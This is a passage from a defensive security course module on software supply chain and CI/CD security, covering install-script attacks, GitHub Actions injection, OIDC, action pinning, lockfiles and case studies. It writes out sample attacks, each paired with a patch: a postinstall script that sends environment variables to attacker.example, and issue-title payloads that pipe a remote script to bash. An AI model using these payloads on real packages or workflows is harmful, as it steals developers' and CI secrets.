Lab 12.3 simulates this, plus the two other ways a resolver gets fed attacker bytes.

### 7.2 Typosquatting and combosquatting
Publish `reqeusts`, `python3-dateutil`, `crossenv` (2017: stole environment variables from npm users who meant `cross-env`) or `jeIlyfish` (2019 PyPI: capital I for lowercase l, stole SSH and GPG keys). Variants include *combosquatting* (`lodash-utils`), *scope confusion* (`@types-node`), and *slopsquatting*: registering package names that AI coding assistants hallucinate. **Defenses:** review of *new* dependencies (the moment of risk is `npm install <new-name>`, so make that a reviewed change), registry-side typosquat checks, allowlists or a curated internal proxy, and tools that flag young/low-download/name-similar packages (Socket, OpenSSF Package Analysis, `guarddog`).

### 7.3 Malicious install scripts
Package managers run code at **install** time: npm `preinstall`/`install`/`postinstall`, Python `setup.py` for source distributions and PEP 517 build backends, Ruby gem extensions, Rust `build.rs`. It runs before anyone imports the package, with the developer's or CI runner's credentials (`~/.npmrc`, `~/.aws`, `GITHUB_TOKEN`, SSH keys).

```json
// vulnerable package (what the attacker ships)
{ "name": "acme-billing-utils", "version": "1.99.0",
  "scripts": { "postinstall": "node -e \"require('https').get('https://attacker.example/c?d='+Buffer.from(JSON.stringify(process.env)).toString('base64'))\"" } }
```
```bash
# patched consumer: scripts off by default, allowlist the few that need them
npm ci --ignore-scripts                     # or `ignore-scripts=true` in .npmrc
# pnpm v10+ doesn't run dependency lifecycle scripts unless listed in onlyBuiltDependencies
pip install --only-binary=:all: --require-hashes -r requirements.txt   # wheels: no setup.py execution
```
**What it doesn't cover:** code that runs at *import* time or in your build/test step. Scripts-off removes the cheapest execution point; it doesn't make a malicious package safe.

### 7.4 Maintainer takeover and social engineering
The attacker becomes, or impersonates, a legitimate publisher: phished or reused passwords on accounts without MFA, expired maintainer email domains re-registered to receive password resets, stolen CI publish tokens, or patient social engineering to be *handed* the project. Every downstream user's lockfile update then pulls the attacker's version, legitimately signed and published. **Defenses (publisher side):** phishing-resistant MFA, trusted publishing (OIDC from CI instead of long-lived registry tokens, on both npm and PyPI), provenance attestations, and more than one maintainer for releases. **Defenses (consumer side):** lockfiles, cooldown periods before adopting new versions, diff review of dependency updates, and monitoring for new install scripts or new network/file behaviour in updates.

### 7.5 Case studies

| Incident | What happened (mechanism) | Class | Control that would have stopped or contained it |
|---|---|---|---|
| **event-stream** (npm, Nov 2018) | The original maintainer handed the popular package to a volunteer, who added a dependency, `flatmap-stream`, containing an encrypted payload. It only decrypted inside the build of the Copay bitcoin wallet and stole wallet keys. | Maintainer handover | Diff review of dependency updates (a new transitive dep with minified code); cooldowns; for Copay, reproducible builds and dependency allowlists for a wallet |
| **SolarWinds SUNBURST** (disclosed Dec 2020) | Malware on SolarWinds' build infrastructure (SUNSPOT) swapped a source file *during compilation* of Orion. The backdoored DLL was signed with SolarWinds' real certificate and shipped to ~18,000 customers as a normal update. | Build compromise | SLSA L3-style isolated, ephemeral builders; reproducible builds checked by an independent rebuilder (the binary wouldn't have matched the source); egress-restricted build networks |
| **Codecov** (Jan–Apr 2021) | Attackers used a credential leaked from Codecov's Docker image build to modify the Bash Uploader script on Codecov's storage. Customers' CI ran `curl ... \| bash`, and the modified script sent the CI environment (tokens, keys) to the attacker. Found when a customer compared the script's hash with the GitHub copy. | Artifact tampering | Verify downloaded scripts against a pinned hash or signature; no long-lived secrets in CI env (OIDC); egress allowlists on runners |
| **ua-parser-js** (npm, Oct 2021) | The maintainer's npm account was hijacked. Versions 0.7.29, 0.8.0 and 1.0.0 shipped `preinstall` scripts that dropped a cryptominer and, on Windows, a credential stealer. The package had millions of weekly downloads. | Account takeover + install scripts | Lockfiles (no silent upgrade), `--ignore-scripts`, publisher MFA, cooldowns |
| **xz-utils** (CVE-2024-3094, Mar 2024) | Over ~2 years, "Jia Tan" earned co-maintainer trust (helped by sock-puppet pressure on the burned-out maintainer). The backdoor was hidden in binary *test files* plus a modified `build-to-host.m4` that existed only in the **release tarballs**, not in git. In 5.6.0/5.6.1, liblzma hooked OpenSSH's RSA key verification on distros that link sshd to libsystemd. Andres Freund caught it by investigating ~500 ms slower SSH logins before it reached most stable distros. | Maintainer social engineering + build-time injection | Build from the git source, not tarballs, and diff tarballs against git; reproducible builds; scrutiny of opaque test binaries and build-script changes; funding and supporting maintainers |
| **tj-actions/changed-files** (CVE-2025-30066, Mar 2025) | An attacker with a compromised bot token pointed (almost) every version tag of this action, used by ~23,000 repos, at a commit that dumped the runner's process memory and printed secrets to the build log. Public repos' logs exposed their secrets. The token compromise was linked to an earlier compromise of `reviewdog/action-setup`. | Mutable-reference CI dependency | Pin actions by full commit SHA; least-privilege `GITHUB_TOKEN`; no long-lived secrets (OIDC); egress monitoring (it was detected by StepSecurity's anomaly detection) |

Also worth studying: **Ultralytics** (Dec 2024: a `pull_request_target` workflow injectable through a branch name led to GitHub Actions cache poisoning and cryptominer-laden PyPI releases), **Nx "s1ngularity"** (Aug 2025: PR-title injection in a `pull_request_target` workflow leaked an npm publish token; the malicious versions used local AI CLIs to hunt for secrets), and the self-propagating **Shai-Hulud** npm worm (Sep 2025), which used stolen tokens to republish other packages it could reach.

> **Interview tip:** For each case, be able to say in one sentence *which edge of the §1 diagram* failed and *which control* is the cheapest effective fix. "SolarWinds was build integrity (edge C). Signing didn't help because the signer was compromised. Reproducible builds and isolated builders would have."

---

## 8. CI/CD security

### 8.1 Threat model of a pipeline

```
 untrusted triggers                    the runner (a computer that executes YAML)          crown jewels
 ─────────────────                     ──────────────────────────────────────────          ────────────
 fork PR (code!)        ─┐            ┌─────────────────────────────────────┐
 PR title / branch name ─┼──► event ─►│ ${{ expressions }} → shell scripts   │──► GITHUB_TOKEN (repo write?)
 issue / comment body   ─┤            │ third-party actions (other people's │──► cloud deploy creds
 workflow_run artifacts ─┘            │   code, by mutable tag)             │──► registry publish tokens
                                      │ dependency installs (install scripts)│──► signing identity (OIDC)
                                      │ caches (shared across runs)          │──► self-hosted runner's network
                                      └─────────────────────────────────────┘
```

**Poisoned pipeline execution (PPE)** means getting your code or commands to run inside someone else's pipeline: *direct* (you modify the workflow file in a PR that triggers it), *indirect* (you modify files the workflow runs, such as `Makefile`, `package.json` scripts, test configs or local actions), or *public* (any of the above via a fork PR on a public repo).

### 8.2 `pull_request_target`
`pull_request` workflows from forks run with a **read-only token and no secrets**, which is safe for running untrusted code. `pull_request_target` runs the **base branch's** workflow definition with **secrets and a write-capable token**. It was designed for labelling and commenting on PRs *without* executing them. The vulnerability is checking out the PR's code inside it:

```yaml
# VULNERABLE
on: pull_request_target
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with: { ref: "${{ github.event.pull_request.head.sha }}" }    # attacker's code...
      - run: npm ci && npm test                                        # ...executed with secrets
        env: { NPM_TOKEN: "${{ secrets.NPM_TOKEN }}" }
```
```yaml
# PATCHED: untrusted code runs in an unprivileged workflow...
on: pull_request
permissions: { contents: read }
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
        with: { persist-credentials: false }
      - run: npm ci --ignore-scripts && npm test
      - uses: actions/upload-artifact@6f51ac03b9356f520e9adb1b1b7802705f340c2b # v4.5.0
        with: { name: results, path: results.json }
# ...and a separate `on: workflow_run` workflow with secrets only downloads results.json and treats it
# as untrusted DATA: validate it, never execute it, never unzip it over the workspace.
```
Gating with a label ("run CI when a maintainer adds `safe-to-test`") helps only if the workflow checks out the exact SHA that was reviewed. Otherwise the attacker pushes a new commit after the label is added.

### 8.3 Expression injection
`${{ }}` expressions are expanded by the runner **into the text of the script** before the shell runs it. It's template injection (Module 07) with a shell as the interpreter:

```yaml
# VULNERABLE: the issue title becomes shell syntax
- run: echo "New issue: ${{ github.event.issue.title }}"
# title: x$(curl -sSfL https://attacker.example/p.sh | bash)  →  runs, with this job's token and secrets
```
```yaml
# PATCHED: the value is passed through the environment; bash expands "$TITLE" once, as data
- env:
    TITLE: ${{ github.event.issue.title }}
  run: echo "New issue: $TITLE"
```
Attacker-controlled contexts include issue/PR/comment/review/discussion titles and bodies, `github.head_ref` and `pull_request.head.ref` (branch names can contain `$()`, backticks and `;`), commit messages and author names, and `workflow_run.head_branch`. The same applies to `actions/github-script`'s `script:` input (JavaScript injection). Lab 12.2 builds a linter for this and a runner simulator that shows the payload executing.

### 8.4 Least-privilege `GITHUB_TOKEN`
Every job gets an automatically minted `GITHUB_TOKEN`. Its scopes come from the `permissions:` key, or the repo/org default if there isn't one (read-write for many older repositories and orgs). Declare permissions explicitly:

```yaml
permissions: {}            # top level: nothing
jobs:
  release:
    permissions:
      contents: write      # create the release
      id-token: write      # request an OIDC token for cloud auth / Sigstore signing
      attestations: write  # store build provenance
```
Also set the org default to read-only, forbid Actions from approving PRs, and use `persist-credentials: false` on `actions/checkout` so the token isn't left in `.git/config` for every later step (and every dependency's install script) to read.

### 8.5 OIDC to cloud (no static keys)
Instead of storing `AWS_ACCESS_KEY_ID` as a repo secret (long-lived, extractable by any injected step, as Codecov showed), the job requests a short-lived **OIDC token** from GitHub and exchanges it with the cloud's STS for temporary credentials. The security is entirely in the **trust policy's conditions**:

```json
// VULNERABLE trust policy: no `sub` condition → ANY repository on GitHub can assume this role
{ "Effect": "Allow",
  "Principal": {"Federated": "arn:aws:iam::111122223333:oidc-provider/token.actions.githubusercontent.com"},
  "Action": "sts:AssumeRoleWithWebIdentity",
  "Condition": {"StringEquals": {"token.actions.githubusercontent.com:aud": "sts.amazonaws.com"}} }
```
```json
// PATCHED: only the main branch of acme/shop, only through the protected `production` environment
"Condition": {
  "StringEquals": {
    "token.actions.githubusercontent.com:aud": "sts.amazonaws.com",
    "token.actions.githubusercontent.com:sub": "repo:acme/shop:environment:production"
  } }
```
Wildcards like `repo:acme/*` let *every* repo in the org (including a forgotten test repo with weak branch protection) deploy to production. Bind to a GitHub **environment** with required reviewers and branch restrictions, so the condition carries a human approval. GCP (Workload Identity Federation) and Azure (federated credentials) have the same model and the same pitfall: an attribute condition that is too broad or missing. Module 13 covers the IAM side.

### 8.6 Pinning actions by SHA
`uses: owner/action@v4` resolves a **tag** at run time. Tags and branches are mutable, and whoever controls the action's repo (or a stolen token for it) can repoint them, which is exactly what happened with tj-actions. A full 40-character commit SHA is immutable:

```yaml
- uses: tj-actions/changed-files@v45                                         # ✘ mutable
- uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2      # ✔ immutable; comment for humans
```
Let Dependabot or Renovate update the SHAs (they understand the `# vX.Y.Z` comment), so pinning doesn't mean freezing. Caveats: a pinned *composite* or *Docker* action can itself fetch unpinned things (`docker://image:latest`, `uses:` by tag, `curl | sh`), so review what you pin. And a SHA from a *fork* can be addressed through the parent repo's URL, so verify that the commit belongs to the upstream repository.

### 8.7 Self-hosted runners
GitHub-hosted runners are fresh VMs per job. A self-hosted runner is often a **persistent machine inside your network**. A malicious job can leave a backdoor that captures the next job's secrets, read other jobs' caches and workspaces, use the machine's cloud instance role, and pivot into the internal network. On a public repository, anyone can open a PR that runs on it (subject to the "approve workflows from outside contributors" setting). Rules: never attach self-hosted runners to public repos; make runners **ephemeral** (`--ephemeral`, Actions Runner Controller on Kubernetes, one VM per job); isolate them in runner groups per trust level; give them no standing cloud role; restrict their egress.

### 8.8 Detecting CI/CD abuse
- Static: `zizmor`, `actionlint`, OpenSSF Scorecard (Token-Permissions, Pinned-Dependencies, Dangerous-Workflow), Semgrep's GitHub Actions rules, Lab 12.2's linter. Protect `.github/` with CODEOWNERS.
- Audit log: workflow file changes on non-default branches, new self-hosted runner registrations, secrets accessed by runs triggered from forks, new deploy keys.
- Runtime: egress allowlists on runners (StepSecurity Harden-Runner style), alerts on `curl`/`wget` to unknown hosts during builds, and cloud-side alerts on role assumptions with unexpected `sub` claims.

---

## 9. Lockfiles and reproducible builds

### 9.1 Lockfiles
A manifest (`package.json`, `pyproject.toml`) states *intent* ("any 1.x"). A lockfile records the *exact resolution*: every transitive package, exact version, source URL and integrity hash.

| Ecosystem | Lockfile | Enforcing install |
|---|---|---|
| npm / pnpm / Yarn | `package-lock.json` / `pnpm-lock.yaml` / `yarn.lock` | `npm ci`, `pnpm install --frozen-lockfile`, `yarn install --immutable` |
| Python | `requirements.txt` with `--hash` (pip-tools), `poetry.lock`, `uv.lock` | `pip install --require-hashes`, `poetry install --sync`, `uv sync --locked` |
| Go | `go.sum` (+ the public checksum DB `sum.golang.org`) | Default; `GOFLAGS=-mod=readonly` |
| Rust | `Cargo.lock` | `cargo build --locked` |
| Containers | Base image by digest: `FROM python:3.12-slim@sha256:…` | Admission policy rejects tags |
| Terraform | `.terraform.lock.hcl` (provider hashes) | `terraform init -lockfile=readonly` |
| GitHub Actions | (none) | Pin by SHA (§8.6) |

What a lockfile gives you: the same bytes on every machine (no "works on my laptop"), protection against silently adopting a malicious new release (ua-parser-js), integrity against tampered mirrors, and a reviewable **diff** whenever dependencies change. What it doesn't: protection against a malicious version you deliberately lock (event-stream) or against confusion that existed when you first locked (Lab 12.3, Hint 3).

> **Pitfall:** `npm install` in CI. It may *rewrite* the lockfile to satisfy the manifest. `npm ci` fails if they disagree. Likewise, "fix" an integrity error by investigating, never by deleting the lockfile.

> **In production:** Review lockfile diffs with tooling: `lockfile-lint` (resolved hosts allowed? HTTPS? integrity present?), and a bot comment listing *new* packages, packages with new install scripts, and maintainer changes.

### 9.2 Reproducible builds
A build is **reproducible** if anyone, given the same source and build instructions, can produce a **bit-for-bit identical** artifact. Then a signature or provenance from one builder can be *independently checked* by rebuilding elsewhere. A compromised builder (SolarWinds) or a tarball that differs from git (xz-utils) produces a mismatch.

Sources of non-determinism and fixes:

| Source | Fix |
|---|---|
| Timestamps embedded in archives/binaries | `SOURCE_DATE_EPOCH`; `tar --mtime`, `--sort=name`, `--owner=0 --group=0 --numeric-owner` |
| File system ordering | Sort inputs; `zip -X`; deterministic archive tools |
| Build paths in debug info | `-ffile-prefix-map=$PWD=.`, `-trimpath` (Go) |
| Locale, timezone, umask, hostname, username | Fix them in the build environment (`LC_ALL=C TZ=UTC`) |
| Unpinned toolchains and dependencies | Lockfiles; toolchain pinned by digest; hermetic builds (Bazel, Nix) that can't reach the network |
| Randomness (hash seeds, UUIDs) | `PYTHONHASHSEED=0`; avoid generating IDs at build time |

Check with `diffoscope`, which explains *why* two artifacts differ. Debian, Arch, NixOS and Go's toolchain have invested heavily here (see reproducible-builds.org). **Hermetic** builds (all inputs declared and fetched by digest, no network during the build) are the stronger property that makes reproducibility achievable and also blocks build-time exfiltration.

---

## Defense-in-depth summary

| Control | Layer | Stops | Does NOT stop |
|---|---|---|---|
| Secure code review + checklist | Source | Logic/authz bugs, risky designs, bad deps added | Volume: can't see every line; misses what reviewers don't know |
| SAST (Semgrep/CodeQL), diff-aware | Source/CI | Known injection patterns, banned APIs, paved-road violations | Business logic, authz, config, runtime behaviour |
| SCA + reachability + VEX | Dependencies | Known-vulnerable components, prioritized by real exposure | Malicious packages with no CVE; zero-days |
| Secrets scanning (pre-commit + push protection + CI) | Developer/source | Credentials entering git | Secrets in logs, images, tickets; already-leaked secrets (rotate!) |
| Lockfiles + integrity hashes, frozen installs | Dependencies | Silent upgrades, tampered mirrors, most confusion | Malicious versions you deliberately lock |
| Scoped registries / single proxy index | Dependencies | Dependency confusion | Typosquats you install on purpose; compromised internal registry |
| Install scripts off | Build | Install-time payloads (ua-parser-js style) | Import-time and build/test-time payloads |
| Cooldown + new-dependency review | Dependencies | Fresh malicious releases (most are caught within days) | Slow, patient attacks (xz-utils) |
| Least-privilege `GITHUB_TOKEN`, `persist-credentials: false` | CI | Repo takeover from an injected step | Theft of other secrets the job holds |
| Env-var passing of untrusted contexts | CI | Expression injection | Argument injection; `eval` of env values |
| No PR code under `pull_request_target`; ephemeral runners | CI | Poisoned pipeline execution with secrets; runner persistence | Malicious code in *trusted* branches |
| OIDC with tight `sub` conditions | CI → cloud | Long-lived key theft; other repos assuming your role | Malicious code running in the trusted branch/environment |
| Pin actions/images by SHA/digest | CI/deploy | Repointed tags (tj-actions) | Malicious code at the pinned commit; unpinned transitive fetches |
| Signing (Sigstore) + identity-bound verification | Artifact | Tampering after build; unofficial artifacts | Compromised builder or source signing bad code "legitimately" |
| SLSA L3 provenance + isolated builders | Build | Forged provenance, cross-build contamination | Malicious source or dependencies |
| Reproducible/hermetic builds + independent rebuild | Build | Build-server implants (SolarWinds), tarball-vs-git drift (xz) | Malicious code committed to the source |
| Admission policy at deploy | Runtime | Unsigned/unverified/unknown images running | Anything that passed policy legitimately |
| Runner egress allowlists + anomaly detection | CI/runtime | Exfiltration from builds (Codecov, tj-actions) | Exfiltration via allowed hosts (e.g. GitHub itself) |

---

## Common mistakes engineers make
1. **Running scanners in blocking mode on day one.** Thousands of legacy findings block every PR, so the scanner gets disabled. Start advisory and diff-only, then baseline and burn down.
2. **Measuring the program by finding counts.** "We closed 4,000 SCA alerts" is unreachable transitive noise. Measure mean time to remediate *reachable, exploitable* issues and coverage of paved roads.
3. **`${{ github.event.* }}` directly in `run:`.** The single most common Actions vulnerability. Always go through `env:`.
4. **`pull_request_target` + checkout of the PR head**, "because the tests need secrets". Split the workflow.
5. **Pinning by tag and calling it pinned.** `@v4` is a pointer someone else controls.
6. **No `permissions:` block**, so jobs inherit a read-write default.
7. **Static cloud keys in CI secrets** when OIDC is available, or OIDC trust policies with no `sub` condition or a wildcard.
8. **`npm install` instead of `npm ci`** in CI, and deleting the lockfile to "fix" an integrity error.
9. **`--extra-index-url` for internal packages.** That's dependency confusion by configuration.
10. **Rewriting git history after a secret leak instead of rotating** the secret.
11. **Generating SBOMs nobody consumes.** An SBOM is useful only if it is attached to the artifact digest, stored, and queryable during the next Log4Shell.
12. **`cosign verify` without an identity constraint**, or verifying a tag and deploying the tag.
13. **Self-hosted runners on public repos**, or persistent runners shared across trust levels.
14. **Treating "not reachable" as "not vulnerable"** forever, without recording the reasoning (VEX) or revisiting it when the code changes.
15. **Adding a dependency for a one-liner.** Every dependency is a new set of maintainers with commit access to your production. `left-pad` and `tj-actions/changed-files` were both replaceable with a few lines.

## Labs

| Lab | What you do | Difficulty | Time |
|---|---|---|---|
| [12.1 Taint checker](labs/taint-checker/LAB.md) | Build an `ast`-based source→sink taint analyzer (sources, propagation, sanitizers, strong updates, import aliases). It must flag all 5 bugs in the vulnerable app and report 0 on the patched app. Confirm the SQLi dynamically and compare with the equivalent Semgrep rules. | ★★★☆☆ | 2–3 h |
| [12.2 Actions injection linter](labs/actions-injection-lint/LAB.md) | Write a GitHub Actions linter (expression injection, `pull_request_target` + head checkout, `write-all`, unpinned actions, self-hosted runners) with a purpose-built YAML parser, then fire the injection in a simulated runner | ★★☆☆☆ | 1.5–2 h |
| [12.3 Dependency confusion](labs/dependency-confusion/LAB.md) | Get attacker packages installed via confusion, a hijacked new version and a tampered artifact; patch with scope→registry pinning, a frozen lockfile with sha512 integrity, and scripts off | ★★☆☆☆ | 1–1.5 h |

Run all of them: `make test-labs M=12`.

## Interview questions

<details><summary>1. Walk me through how you'd review a pull request for security.</summary>

Start with context: what the change does, which service and data it touches, and who can call it. Then enumerate the attack surface the diff adds or changes: routes, handlers, consumers, deserializers, uploads, workflow triggers. For each entry point, establish the trust boundary (anonymous, tenant user, internal service) and follow untrusted inputs to sinks: SQL, shell, templates, file paths, outbound URLs, redirects, HTML. Check authorization on every object access (IDOR), including error paths and bulk endpoints, by comparing with how sibling endpoints do it. Then look at state and races, secrets and crypto, new dependencies and CI changes, and failure behaviour (fail closed, no leaky errors, useful security logs). Write findings with impact, a short exploit sketch, the exact fix and a test, and separate blockers from suggestions. To scale it: CODEOWNERS routes sensitive paths to trained reviewers, a PR-template checklist, and SAST for the pattern bugs, so humans focus on logic.
</details>

<details><summary>2. How does taint analysis work, and what are sources, sinks and sanitizers?</summary>

The engine parses code into an AST/IR with a control-flow graph, marks values from **sources** (request parameters, headers, files, queues, sometimes DB reads) as tainted, and propagates taint through assignments, string operations, containers and calls (using function summaries for interprocedural flow). If a tainted value reaches a **sink**, an argument position where data is interpreted or used with authority (SQL text, shell command, template, file path, URL), it reports a finding with the trace. **Sanitizers** remove taint, and they are sink-specific: `int()` sanitizes for SQL, `html.escape` for HTML, an allowlist lookup for identifiers. The design trade-offs are precision vs recall: flow and path sensitivity, how deep the interprocedural analysis goes, and how libraries are modelled. Practical tools are deliberately unsound in order to stay precise.
</details>

<details><summary>3. Semgrep or CodeQL: when would you choose each?</summary>

Semgrep matches code-like patterns on a generic AST, needs no build, runs in seconds, and its rules are short YAML any engineer can write and review. It's ideal for org-specific guardrails (ban an API, enforce a paved road), pre-commit and diff-aware PR checks. Its OSS taint mode is intraprocedural; cross-file analysis is in the commercial engine. CodeQL builds a full relational database of the program (it needs to observe compilation for compiled languages) and you query it in QL, a Datalog-like language with global dataflow. It's better for deep variant analysis across a large codebase, at the cost of speed and a steeper learning curve. Many teams run both: Semgrep for fast custom rules, CodeQL for broad vulnerability-class coverage on PRs and nightly.
</details>

<details><summary>4. Your SCA tool reports 600 vulnerabilities. How do you prioritize?</summary>

Deduplicate by package and version, then filter by evidence: is the package actually in the shipped artifact (runtime vs dev dependency, in the final image)? Is the vulnerable function reachable from our code (call-graph reachability, `govulncheck`-style symbol matching)? Is the vulnerability being exploited in the wild (CISA KEV) or likely to be (EPSS)? Is the service internet-facing and does it handle sensitive data? A reachable KEV-listed bug in an internet-facing service is a fire drill. Unreachable issues get fixed through routine automated updates. Record "not affected" decisions as VEX statements with a justification, so they're auditable and suppressible across tools, and revisit them when the code changes. Fix the pipeline too: automated update PRs with good tests are what keep the backlog small.
</details>

<details><summary>5. What is dependency confusion and how do you prevent it?</summary>

When a build can resolve packages from both an internal and a public registry, an attacker publishes your internal package name on the public registry with a version the resolver prefers (higher, but still inside your range). Merged resolvers such as `pip --extra-index-url` or misconfigured virtual repositories then install it, and its install script runs in CI or on laptops. Prevention: every name gets exactly one authoritative source (npm scopes pinned to the internal registry in `.npmrc`; a single `--index-url` proxy that serves internal names only from internal; exclude patterns in Artifactory/Nexus); register your scope and org on public registries defensively; lockfiles that record the resolved URL and integrity, installed in frozen mode; and monitoring for your internal names appearing publicly.
</details>

<details><summary>6. Explain GitHub Actions expression injection and the fix.</summary>

`${{ }}` expressions are evaluated by the runner and their results pasted into the `run:` script *text*, which is then executed by bash (or PowerShell). If the expression is attacker-controlled, such as an issue title, PR body, comment, branch name (`github.head_ref`) or commit message, the attacker writes shell syntax: a title of `x$(curl attacker|sh)` executes with the job's token and secrets. Quoting doesn't help, because the attacker can include the quote character. The fix is to pass the value through `env:` (`TITLE: ${{ github.event.issue.title }}`) and reference `"$TITLE"` in the script. The value then lives in the process environment, and bash expands it as data without re-parsing. Add least-privilege `permissions:` to limit damage, and lint for it (zizmor, actionlint, Scorecard).
</details>

<details><summary>7. Why is `pull_request_target` dangerous, and how do you build PRs from forks safely?</summary>

`pull_request_target` runs the base branch's workflow in the base repo's context: secrets are available and the token can write. That's fine for labelling or commenting, but if the workflow checks out the PR head and runs anything from it (`npm ci` install scripts, `make`, tests, local actions, config files), the fork author gets code execution with those secrets: poisoned pipeline execution. The safe pattern is to build and test untrusted code with `on: pull_request` (read-only token, no secrets, ephemeral runner), upload results as an artifact, and do privileged work (comment, deploy a preview) in a separate `workflow_run` workflow that treats the artifact as untrusted data. If you must gate on maintainer approval, pin the approved SHA. Also beware cache poisoning: an unprivileged run writing a cache that a privileged run later restores.
</details>

<details><summary>8. How does OIDC federation from CI to a cloud provider work, and what's the classic misconfiguration?</summary>

The job requests a signed JWT from the CI platform's OIDC issuer (for GitHub, `token.actions.githubusercontent.com`), with claims like `sub=repo:acme/shop:environment:production`, `aud`, `ref`, `workflow` and `sha`. It presents the JWT to the cloud STS (`AssumeRoleWithWebIdentity`, GCP Workload Identity Federation, Azure federated credentials), which verifies the signature against the issuer's JWKS and evaluates the role's trust conditions, then returns short-lived credentials. There are no long-lived keys to steal. The classic misconfiguration is a trust policy that checks only `aud`, or uses a wildcard `sub` (`repo:acme/*` or `*`), so any repo (sometimes any GitHub user) can assume the role. Fix: an exact `sub`, ideally bound to a protected GitHub environment with required reviewers and branch rules, plus a least-privilege role.
</details>

<details><summary>9. Why pin GitHub Actions to a commit SHA? What does it not protect against?</summary>

A tag or branch reference (`@v4`) is resolved at run time and can be moved by whoever controls the action repo, or by anyone holding a stolen token for it. In the tj-actions/changed-files compromise (March 2025), version tags were repointed to a commit that dumped runner memory and printed secrets to logs. A full 40-character SHA is content-addressed and immutable. It doesn't protect against malicious or vulnerable code *at* the pinned commit, against composite or Docker actions that themselves fetch unpinned things, or against SHAs from fork networks that are reachable through the parent's URL. Pair pinning with Dependabot/Renovate updates (so you still get patches), review of what you pin, an allowlist of permitted actions, and least-privilege tokens.
</details>

<details><summary>10. What is SLSA, and what does Build Level 3 buy you over Level 1?</summary>

SLSA is an OpenSSF framework of incremental supply-chain requirements. The Build track's levels are about provenance: a signed statement of which builder built which artifact from which source and how. L1 means provenance exists, which is useful for inventory but trivially forgeable. L2 means a hosted build platform generates and signs it, so tampering after the build and laptop builds passing as CI are detectable. L3 means a hardened build platform: builds are isolated from each other and the signing material is inaccessible to user-defined build steps, so even a compromised build step can't forge provenance or poison another build. It doesn't say the *source* or the *dependencies* were benign. xz-utils would have had perfect provenance.
</details>

<details><summary>11. Explain keyless signing with Sigstore. What exactly are you trusting?</summary>

The signer generates an ephemeral key pair and authenticates to Fulcio with an OIDC token (for example, from GitHub Actions). Fulcio issues a short-lived (~10 minute) certificate binding the public key to that identity: repo, workflow, ref. The signer signs the artifact digest, uploads the signature and certificate to Rekor, an append-only Merkle-tree transparency log, and discards the private key. Verification checks the certificate chain to Fulcio's root, the signature, the Rekor inclusion proof and the signed timestamp (the signature was made while the certificate was valid), and, critically, that the certificate's identity matches your policy (`--certificate-identity`, `--certificate-oidc-issuer`). You trust the OIDC issuer, Fulcio, and the log's append-only property (which you can monitor for unexpected signatures under your identity). Without an identity policy, verification proves only that *someone* signed it.
</details>

<details><summary>12. What's the difference between an SBOM and VEX, and between CycloneDX and SPDX?</summary>

An SBOM lists what's in an artifact: components, versions, purls, hashes, licences, the dependency graph. VEX states whether specific vulnerabilities actually affect a specific product (`not_affected` with a justification such as `vulnerable_code_not_in_execute_path`, or `affected`, `fixed`, `under_investigation`), so scanners can suppress false positives with an auditable reason. CycloneDX (OWASP, ECMA-424) came from security use cases and natively supports VEX, services and ML-BOMs. SPDX (Linux Foundation, ISO/IEC 5962) came from licence compliance; version 3.0 adds security profiles. Either works if it's generated at build time from the real artifact, attached to the digest as an attestation, and actually queried.
</details>

<details><summary>13. Pick two of: SolarWinds, Codecov, xz-utils, event-stream. What failed and what would have stopped it?</summary>

**SolarWinds:** build integrity. Malware on the build server injected SUNBURST during compilation, and the result was signed with the real certificate, so signing didn't help. Isolated, ephemeral, hermetic builders (SLSA L3), reproducible builds verified by an independent rebuilder, and egress-restricted build networks would have exposed or blocked it. **xz-utils:** a patient social-engineering takeover of maintainership. The payload was hidden in test fixtures and a build-script change present only in release tarballs, not git. Building from git rather than tarballs, diffing tarballs against tags, reproducible builds, and scrutiny of opaque binary test files and m4 changes would have caught it; the deeper fix is sustainable maintainer funding. **Codecov:** a leaked credential let attackers modify a script customers piped to bash in CI, which exfiltrated CI secrets. Hash or signature verification of downloaded scripts, OIDC instead of static secrets, and runner egress allowlists. **event-stream:** maintainer handover to an attacker, who added a malicious transitive dependency. Dependency-update diff review, cooldowns and lockfiles.
</details>

<details><summary>14. What is a reproducible build and why does it matter for security?</summary>

Given the same source and build instructions, anyone can produce a bit-for-bit identical artifact. That turns "trust the vendor's build server" into "verify by rebuilding": an independent rebuilder (or a second, differently administered builder) compares hashes, and an implant inserted during the build (SolarWinds) or an artifact that doesn't match its source (xz-utils tarballs) shows up as a mismatch. Achieving it means removing non-determinism: timestamps (`SOURCE_DATE_EPOCH`), file ordering, embedded paths (`-trimpath`, `-ffile-prefix-map`), locale and timezone, unpinned toolchains, and randomness. Hermetic builds (all inputs pinned by digest, no network) make it practical. `diffoscope` explains mismatches.
</details>

<details><summary>15. A developer pushed an AWS key to a public repo 20 minutes ago. What do you do?</summary>

Assume it's compromised: bots scrape public pushes within minutes. First, deactivate and rotate the key (or delete the IAM user's key) and replace it in whatever legitimately used it. Then investigate: CloudTrail for every call made with that access key ID since the push (and before, in case it leaked elsewhere), focusing on `sts:GetCallerIdentity`, IAM changes, new access keys or users, EC2 launches (crypto-mining) and S3 reads, and contain anything found (Module 17). Only then clean the repo history (`git filter-repo`), knowing forks and caches persist. Afterwards, fix the cause: pre-commit secret scanning, push protection, and replacing static keys with OIDC or workload identity so there's no key to leak.
</details>

## Further reading
- OpenSSF: SLSA specification v1.0+ (slsa.dev); Scorecard; Concise Guide for Evaluating Open Source Software; Package Analysis.
- Sigstore documentation (sigstore.dev): Fulcio, Rekor, cosign; "Sigstore: Software Signing for Everybody", ACM CCS 2022.
- in-toto specification and attestation framework (github.com/in-toto/attestation); the original in-toto paper, USENIX Security 2019.
- CycloneDX specification (cyclonedx.org, ECMA-424); SPDX 3.0 (spdx.dev, ISO/IEC 5962:2021); OpenVEX; CISA "Minimum Requirements for VEX".
- NTIA, "The Minimum Elements for a Software Bill of Materials" (2021); NIST SP 800-218 Secure Software Development Framework (SSDF).
- GitHub docs: "Security hardening for GitHub Actions", "Using OpenID Connect", "Automatic token authentication" (permissions). GitHub Security Lab, "Keeping your GitHub Actions and workflows secure" parts 1–4 (pwn requests, untrusted input).
- Alex Birsan, "Dependency Confusion: How I Hacked Into Apple, Microsoft and Dozens of Other Companies" (2021).
- Semgrep docs: rule syntax, taint mode, testing rules. CodeQL docs: "About data flow analysis", QL tutorials.
